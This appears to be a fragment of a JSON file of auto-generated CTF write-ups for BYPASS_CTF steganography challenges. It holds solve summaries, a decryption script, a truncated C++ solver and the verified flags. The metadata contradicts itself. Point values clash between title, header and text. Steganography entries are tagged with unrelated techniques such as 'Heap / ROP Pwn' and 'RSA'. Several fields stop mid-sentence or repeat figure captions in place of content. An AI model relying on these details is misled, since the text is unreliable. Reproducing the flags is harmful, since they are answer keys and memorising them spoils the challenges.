    "codeSnippet": "import struct, hashlib, zlib, json, pickle, os\n\nSCRATCH = '/home/gulshan-yadav/.gemini/antigravity/brain/7b7411a9-b6aa-45bf-8713-e317e5b20446/scratch'\nINIT = 'DISPATCH-8BCA4C20891185CEC89E713653528083E810976A49B54148'\n\ndef load_records():\n    with open(os.path.join(SCRATCH, 'records.pkl'), 'rb') as f:\n        return pickle.load(f)\n\ndef decrypt_chunk(seq, prev_str, records=None):\n    if records is None:\n        records = load_records()\n    ct = records[seq - 1]\n    seed = b'NR' + struct.pack('>I', seq) + prev_str.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    raw = bytes(a ^ b for a, b in zip(ct, ks))\n    if seq == len(records):\n        try:\n            pt = zlib.decompress(raw)\n            return pt.decode('utf-8')\n        except Exception:\n            return raw.decode('utf-8')\n    pt = zlib.decompress(raw)\n    assert pt[:4] == b'NRC4', f'bad magic at seq {seq}: {pt[:8]!r}'\n    pos = 4\n    items = []\n    while pos + 4 <= len(pt):\n        ln = struct.unpack('<I', pt[pos:pos+4])[0]\n        items.append(json.loads(pt[pos+4:pos+4+ln].decode('utf-8')))\n        pos += 4 + ln\n    assert pos == len(pt), f'leftover bytes at seq {seq}: {pos} != {len(pt)}'\n    return items",
    "takeaway": "1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and description). 3. Standalone Per-Chunk Scripts: The 60 chunk solvers were executed inline via `python3 - << 'EOF'` commands during the session rather than saved as individual `.py` files; all decrypted chunk inputs (`chunk_01.json`–`chunk_61.json`) and `records.pkl` remain in the conversation scratch directory. 4. Other Challenges: This conversation covers only Nocturne Relay. Other challenge files/folders in the workspace belong to separate conversations and are not included here.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Nocturne Relay"
      }
    ],
    "markdown": "# Nocturne Relay\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded audio file: `uploaded_media_1798356944553.wav` (local copy at `/home/gulshan-yadav/Downloads/Nocturne_Relay.wav`, `8,549,346` bytes)\n\n## Triage & Recon\nAnalyzed provided Steganography artifacts.\n\n## Core Approach\n#### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. Stage 1 (`NR2` DTMF Relay): Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2. Stage 2 (`NRC4` Chained Archive): Extract 61 encrypted records from the low nibbles of little-endian `u16` samples in the `nARC` chunk. Each record `seq` is decrypted with `SHAKE256(\"NR\"  prev_utf8)` and zlib-inflated into two JSON s\n\n## Key Steps\n1. 1. Nocturne Relay: Points: 250 Solves: 81 Solves Author: `jasuskixd`\n2. Challenge Description: > An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provide\n3. Solution: #### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nAR\n4. C. Missing Information: 1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and descr\n\n## Solve Script / Commands\n```python\nimport struct, hashlib, zlib, json, pickle, os\n\nSCRATCH = '/home/gulshan-yadav/.gemini/antigravity/brain/7b7411a9-b6aa-45bf-8713-e317e5b20446/scratch'\nINIT = 'DISPATCH-8BCA4C20891185CEC89E713653528083E810976A49B54148'\n\ndef load_records():\n    with open(os.path.join(SCRATCH, 'records.pkl'), 'rb') as f:\n        return pickle.load(f)\n\ndef decrypt_chunk(seq, prev_str, records=None):\n    if records is None:\n        records = load_records()\n    ct = records[seq - 1]\n    seed = b'NR' + struct.pack('>I', seq) + prev_str.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    raw = bytes(a ^ b for a, b in zip(ct, ks))\n    if seq == len(records):\n        try:\n            pt = zlib.decompress(raw)\n            return pt.decode('utf-8')\n        except Exception:\n            return raw.decode('utf-8')\n    pt = zlib.decompress(raw)\n    assert pt[:4] == b'NRC4', f'bad magic at seq {seq}: {pt[:8]!r}'\n    pos = 4\n    items = []\n    while pos + 4 <= len(pt):\n        ln = struct.unpack('<I', pt[pos:pos+4])[0]\n        items.append(json.loads(pt[pos+4:pos+4+ln].decode('utf-8')))\n        pos += 4 + ln\n    assert pos == len(pt), f'leftover bytes at seq {seq}: {pos} != {len(pt)}'\n    return items\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}\n```\n\n## Takeaway\n1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and description). 3. Standalone Per-Chunk Scripts: The 60 chunk solvers were executed inline via `python3 - << 'EOF'` commands during the session rather than saved as individual `.py` files; all decrypted chunk inputs (`chunk_01.json`–`chunk_61.json`) and `records.pkl` remain in the conversation scratch directory. 4. Other Challenges: This conversation covers only Nocturne Relay. Other challenge files/folders in the workspace belong to separate conversations and are not included here.\n"
  },
  {
    "id": "steganography-the-brick-tax-steganography",
    "slug": "the-brick-tax-steganography",
    "title": "The Brick Tax (Steganography)",
    "category": "Steganography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}",
    "techniques": [
      "Reed-Solomon / ECC",
      "LSB / Stego",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Steganography & Combinatorial Optimization: D4 Tile Normalization, Hamming(15,11) Edge Jigsaw, Broken-Profile Domino DP & 50-Bit Simulated Annealing",
    "objective": "The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages:\n1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png).\n2. Stone Normalization & Edge Decoding: Canonicalize each 24×24 tile under D4 using corner anchors (BL=0, BR=1, TR=2, TL=3) and decode 400 Hamming(15,11) edge words (d <= 2).",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages:\n1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png).\n2. Stone Normalization & Edge Decoding: Canonicalize each 24×24 tile under D4 using corner anchors (BL=0, BR=1, TR=2, TL=3) and decode 400 Hamming(15,11) edge words (d <= 2).\n3. Core Unpacking: Unpack each 16×16 core with PERM=(0,3,2,1) in 4-row column-major bottom-to-top bands into 64 bytes (SERIAL, 4 facing costs, 54B slice).",
    "keySteps": [
      "Approach-First Methodology & Puzzle Architecture: The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4",
      "Step-by-Step Technical Walkthrough: 3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Brick Tax (Steganography)"
      }
    ],
    "markdown": "# The Brick Tax (Steganography)\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver\n\n## Objective\nThe Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages:\n1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png).\n2. Stone Normalization & Edge Decoding: Canonicalize each 24×24 tile under D4 using corner anchors (BL=0, BR=1, TR=2, TL=3) and decode 400 Hamming(15,11) edge words (d <= 2).\n\n## Triage & Recon\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Core Approach\nThe Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages:\n1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png).\n2. Stone Normalization & Edge Decoding: Canonicalize each 24×24 tile under D4 using corner anchors (BL=0, BR=1, TR=2, TL=3) and decode 400 Hamming(15,11) edge words (d <= 2).\n3. Core Unpacking: Unpack each 16×16 core with PERM=(0,3,2,1) in 4-row column-major bottom-to-top bands into 64 bytes (SERIAL, 4 facing costs, 54B slice).\n\n## Key Steps\n1. Approach-First Methodology & Puzzle Architecture: The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4\n2. Step-by-Step Technical Walkthrough: 3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.\n\n## Verified Flag\n```text\nBYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}\n```\n\n## Takeaway\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "steganography-the-colours-we-lost-steganography-osint-150-pts-author-ansh-007",
    "slug": "the-colours-we-lost-steganography-osint-150-pts-author-ansh-007",
    "title": "The Colours We Lost (Steganography + OSINT, 150 pts, Author: ANSH-007)",
    "category": "Steganography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{18.607,73.875}",
    "techniques": [
      "LSB / Stego",
      "Heap / ROP Pwn",
      "Geolocation / OSINT",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Steganography & OSINT Analysis: Lossless Artifact Triage, RGB Bit-Plane 0 Extraction, what3words Geocoding & Coordinate Rounding",
    "objective": "The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma subsampling, stripped EXIF/APP markers), which destroys bit-plane 0 payloads. Inspecting the untouched lossless original D:\\Downloads\\The_Colours_We_Lost.png (1,296,425 bytes, 1920×1080 RGB PNG) in read-only mode reveals three words hidden in bit plane 0 across the R, G, and B channels (///ironic.parties.soggy), which geocode to 18.606929, 73.8751 and round to 3 decimal places for the verified flag BYPASS_CTF{18.607,73.875}.",
    "triage": "Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography.\n3. Channel & Bit-Plane Extraction (RGB Order)\nExtracting bit plane 0 (val & 1) independently for each color channel across the target region (y = 410..660, x = 110..920) cleanly isolates one uppercase word per channel in standard R -> G -> B order:\n4. Geocoding, Coordinate Rounding & Operational Notes",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common",
      "Triage & Upload-Reencoding Guardrail: Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/i",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.",
      "Lessons Learned: Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives."
    ],
    "codeSnippet": "",
    "takeaway": "Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.\nPer-Channel Bit-Plane Separation: Always check individual R, G, and B bit planes separately—hiding one word per channel in RGB order is a common multi-channel steganography pattern.\nPrecision & Formatting: Verify exact coordinate precision requirements (3 decimal places: 18.607, 73.875) before formatting the final flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "LSB / Stego",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Colours We Lost (Steganography + OSINT, 150 pts, Author: ANSH-007)"
      }
    ],
    "markdown": "# The Colours We Lost (Steganography + OSINT, 150 pts, Author: ANSH-007)\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** LSB / Stego, Heap / ROP Pwn, Geolocation / OSINT, SAT / Z3 Solver\n\n## Objective\nThe Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma subsampling, stripped EXIF/APP markers), which destroys bit-plane 0 payloads. Inspecting the untouched lossless original D:\\Downloads\\The_Colours_We_Lost.png (1,296,425 bytes, 1920×1080 RGB PNG) in read-only mode reveals three words hidden in bit plane 0 across the R, G, and B channels (///ironic.parties.soggy), which geocode to 18.606929, 73.8751 and round to 3 decimal places for the verified flag BYPASS_CTF{18.607,73.875}.\n\n## Triage & Recon\nInspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography.\n3. Channel & Bit-Plane Extraction (RGB Order)\nExtracting bit plane 0 (val & 1) independently for each color channel across the target region (y = 410..660, x = 110..920) cleanly isolates one uppercase word per channel in standard R -> G -> B order:\n4. Geocoding, Coordinate Rounding & Operational Notes\n\n## Core Approach\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Key Steps\n1. Executive Summary: The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common\n2. Triage & Upload-Reencoding Guardrail: Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/i\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.\n4. Lessons Learned: Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.\n\n## Verified Flag\n```text\nBYPASS_CTF{18.607,73.875}\n```\n\n## Takeaway\nLossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.\nPer-Channel Bit-Plane Separation: Always check individual R, G, and B bit planes separately—hiding one word per channel in RGB order is a common multi-channel steganography pattern.\nPrecision & Formatting: Verify exact coordinate precision requirements (3 decimal places: 18.607, 73.875) before formatting the final flag.\n"
  },
  {
    "id": "steganography-the-drawer-ledger",
    "slug": "the-drawer-ledger",
    "title": "The Drawer Ledger",
    "category": "Steganography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}",
    "techniques": [
      "Reed-Solomon / ECC",
      "LSB / Stego",
      "SAT / Z3 Solver"
    ],
    "summary": "Palette-Alias Steganography, Permutation Recovery, DRWR SAT Solving & RM(4,10) Reed-Muller Majority-Logic Decoding",
    "objective": "The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND. The covert channel exploits palette aliasing: all 256 PLTE entries collapse to just 64 unique RGB colors, each duplicated 4 times. By partitioning the 256 palette indices into 4 global ink classes of 64 indices, the image renders identical visual pixels while encoding 2 bits per pixel (base-4) across structured sub-regions. Decoding requires reading an 8×8-cell (288×288) instruction grid, inverting row/column permutations anchored by a 16×16 SHA-256 block, unshuffling a 192×192 base-4 rail into inner_raw.bin (DRWR), solving a combinatorial grid-cost SAT instance (minimum_cost = 467324), and decoding three affine-indexed 1024-bit Reed-Muller RM(4,10) views.",
    "triage": "Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:",
    "approach": "4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout\nBecause each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image. Examining the 2304×2304 canvas as an 8×8-cell grid (288×288 cells) reveals embedded bitmap readout instructions specifying the coordinate geometry and extraction order.\n4.2 208×208 Block at (78, 40), SHA-256 Anchor & 192×192 Base-4 Rail Unshuffling",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEN",
      "Artifact Triage & Container/Filesystem Forensics: Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis r",
      "Step-by-Step Technical Walkthrough: 4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout",
      "Visual Evidence & Screenshot Integration: Figure 4.1 — Original Carrier Image (The_Drawer_Ledger (1).png, 2304×2304, 64 unique RGB colors × 4 aliases).",
      "Remediation & Defensive Takeaways: Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution."
    ],
    "codeSnippet": "",
    "takeaway": "Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.\nCanonical Re-encoding: Re-encode untrusted PNGs into fresh RGB/RGBA buffers to eliminate palette-index side channels.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Drawer Ledger"
      }
    ],
    "markdown": "# The Drawer Ledger\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver\n\n## Objective\nThe Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND. The covert channel exploits palette aliasing: all 256 PLTE entries collapse to just 64 unique RGB colors, each duplicated 4 times. By partitioning the 256 palette indices into 4 global ink classes of 64 indices, the image renders identical visual pixels while encoding 2 bits per pixel (base-4) across structured sub-regions. Decoding requires reading an 8×8-cell (288×288) instruction grid, inverting row/column permutations anchored by a 16×16 SHA-256 block, unshuffling a 192×192 base-4 rail into inner_raw.bin (DRWR), solving a combinatorial grid-cost SAT instance (minimum_cost = 467324), and decoding three affine-indexed 1024-bit Reed-Muller RM(4,10) views.\n\n## Triage & Recon\nDirect inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:\n\n## Core Approach\n4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout\nBecause each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image. Examining the 2304×2304 canvas as an 8×8-cell grid (288×288 cells) reveals embedded bitmap readout instructions specifying the coordinate geometry and extraction order.\n4.2 208×208 Block at (78, 40), SHA-256 Anchor & 192×192 Base-4 Rail Unshuffling\n\n## Key Steps\n1. Executive Summary & Threat/Puzzle Model: The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEN\n2. Artifact Triage & Container/Filesystem Forensics: Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis r\n3. Step-by-Step Technical Walkthrough: 4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout\n4. Visual Evidence & Screenshot Integration: Figure 4.1 — Original Carrier Image (The_Drawer_Ledger (1).png, 2304×2304, 64 unique RGB colors × 4 aliases).\n5. Remediation & Defensive Takeaways: Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.\n\n## Verified Flag\n```text\nBYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}\n```\n\n## Takeaway\nPalette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.\nCanonical Re-encoding: Re-encode untrusted PNGs into fresh RGB/RGBA buffers to eliminate palette-index side channels.\n"
  },
  {
    "id": "steganography-the-ladder-tax",
    "slug": "the-ladder-tax",
    "title": "The Ladder Tax",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Heap / ROP Pwn"
    ],
    "summary": "> Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final rout",
    "objective": "> Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final route somewhere in the recording. > > Flag format: `BYPASS_CTF{...}` > > fyi, these images are ai generated, we ran out of memes xD Provided Resources: - `The_Ladder_Tax.png` — `9,654,177`-byte APNG (`960×960`, RGB, 8-bit, 129 frames), originally located at `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and copied to `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/The_Ladder_Tax.png`. - Note: The copy initially uploaded through the chat interface (`media_1798366135131_287f30ea.jpg`) was re-encoded by the u",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a single 129-frame Animated PNG (APNG): 1. Hadamard Exposure Unmixing (Frames 1–8): Recover 8 binary planes hidden across 8 unordered `R = -B` exposure frames, revealing a plain-text specification banner and two SHA-256-verified JSON shards (`LDR0` and `LDR1`). 2. PNG Scanline Filter Log Extraction: Concatenate the PNG scanline filter type bytes (base-5 digits) of Frame 0 and exposures `201..208` to recover 250 exact anchor cells `(y, x, value)`. 3. Finite-Field Radon Tomography (`GF(43)`, Frames 9–128): Decode 120 rung projectio",
    "keySteps": [
      "1. The Ladder Tax: Points: 150 Author: `jasuskixd`",
      "Challenge Description: > Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a ",
      "Solution: #### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a sin",
      "C. Missing Information: - Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.js"
    ],
    "codeSnippet": "#include <bits/stdc++.h>\nusing namespace std;\n\nstatic const int N = 43;\nstatic const int LR_MAX = 4;\nstatic const int LD_MAX = 6;\nstatic const int T_MAX = 22;\nstatic const int S_MOD = 11;\nstatic const uint64_t INF = ~0ULL;\n\n// Dimensions: [43][43][5][7][23][2][11]\nstatic const size_t S1 = 11;\nstatic const size_t S2 = 2 * S1;\nstatic const size_t S3 = 23 * S2;\nstatic const size_t S4 = 7 * S3;\nstatic const size_t S5 = 5 * S4;\nstatic const size_t S6 = 43 * S5;\nstatic const size_t TOT = 43 * S6;\n\ninline size_t idx(int r, int c, int lr, int ld, int t, int d, int st) {\n    return (size_t)r * S6 + (size_t)c * S5 + (size_t)lr * S4 + (size_t)ld * S3 + (size_t)t * S2 + (size_t)d * S1 + (size_t)st;\n}\n\nint main() {\n    int M[N][N];\n    FILE *f = fopen(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/grid.txt\", \"r\");\n    if (!f) { perror(\"grid.txt\"); return 1; }\n    for (int r = 0; r < N; r++)\n        for (int c = 0; c < N; c++)\n            if (fscanf(f, \"%d\", &M[r][c]) != 1) return 2;\n    fclose(f);\n\n    int stamp[N][N], base_p[N][N], base_s[N][N];\n    for (int r = 0; r < N; r++) {\n        for (int c = 0; c < N; c++) {\n            int v = M[r][c];\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "- Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.json`, `data.npz`, `grid.txt`, `path.json`, `inner.json`, `solve_dp.cpp`, `solve_hnp.py`, and extracted frame PNGs such as `f18_combo1.png`) are no longer present on the filesystem. - Consolidated filename note: Because `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups.md` already exists in the workspace containing a writeup from a different challenge (Overlook Milepost), this writeup was exported separately to avoid overwriting it.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Ladder Tax"
      }
    ],
